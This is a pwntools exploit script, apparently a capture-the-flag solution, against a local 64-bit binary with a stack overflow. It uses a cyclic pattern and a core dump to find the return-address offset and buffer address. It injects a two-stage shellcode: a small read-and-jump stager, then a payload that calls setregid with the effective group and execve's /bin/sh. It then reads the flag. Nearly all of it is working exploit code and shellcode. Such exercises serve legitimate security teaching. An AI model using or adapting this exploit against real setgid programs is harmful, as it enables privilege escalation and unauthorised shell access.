from pwn import *
import os, re

elf = ELF('./stack-ovfl-no-envp-no-argv-64')
context.arch = 'amd64'

# I wrote a 64-bit Stage 1 stager to solve the problem of a small buffer.
#   I set RDI to 0 (stdin), used LEA to point RSI to a safe spot on the
#   stack (0x40 bytes past RSP), and set RAX to 0 (the read syscall).
#   After the syscall executes, I jump directly to RSI to run the new data.

stage1 = asm('''
    .att_syntax
    
    xor %edi, %edi
    lea 0x40(%rsp), %rsi
    mov $100, %dl
    xor %eax, %eax
    syscall
    jmp *%rsi
''')

# Stage 2 is the full payload. Since I now have 100 bytes of space thanks
#   to Stage 1, I can perform the getegid, setregid, and execve sequence
#   without worrying about size constraints.

stage2 = asm('''
    .att_syntax
    push $108
    pop %rax
    syscall
    
    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall
    
    xor %rdx, %rdx
    movabs $0x68732f6e69622f, %rbx
    push %rbx
    
    mov %rsp, %rdi
    xor %rsi, %rsi
    push $59
    pop %rax
    syscall
''')

# I used a cyclic pattern and a core dump to calculate the exact buffer
#   address and the offset to the RIP (return address). This ensures
#   that my jump back to the start of the buffer is precise.

io = elf.process(env={}, setuid=False)
io.sendline(cyclic(128, n=8))
io.wait()
core = io.corefile
buffer_address = core.stack.find(cyclic(8, n=8))
offset = cyclic_find(core.fault_addr, n=8)
os.unlink(core.path)
io = elf.process(env={})

# I constructed the first payload by placing Stage 1 at the start,
#   padding it out to the RIP offset with NOPs, and then appending
#   the address of the buffer using p64().

payload1 = stage1.ljust(offset, b'\x90') + p64(buffer_address)
io.sendafter(b'name: \n', payload1)

# I added a short sleep to allow the process to reach the read() syscall,
#   then I sent Stage 2 preceded by a NOP sled. Stage 1 catches this and
#   immediately executes it.

sleep(0.5)
io.send(b'\x90' * 16 + stage2)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
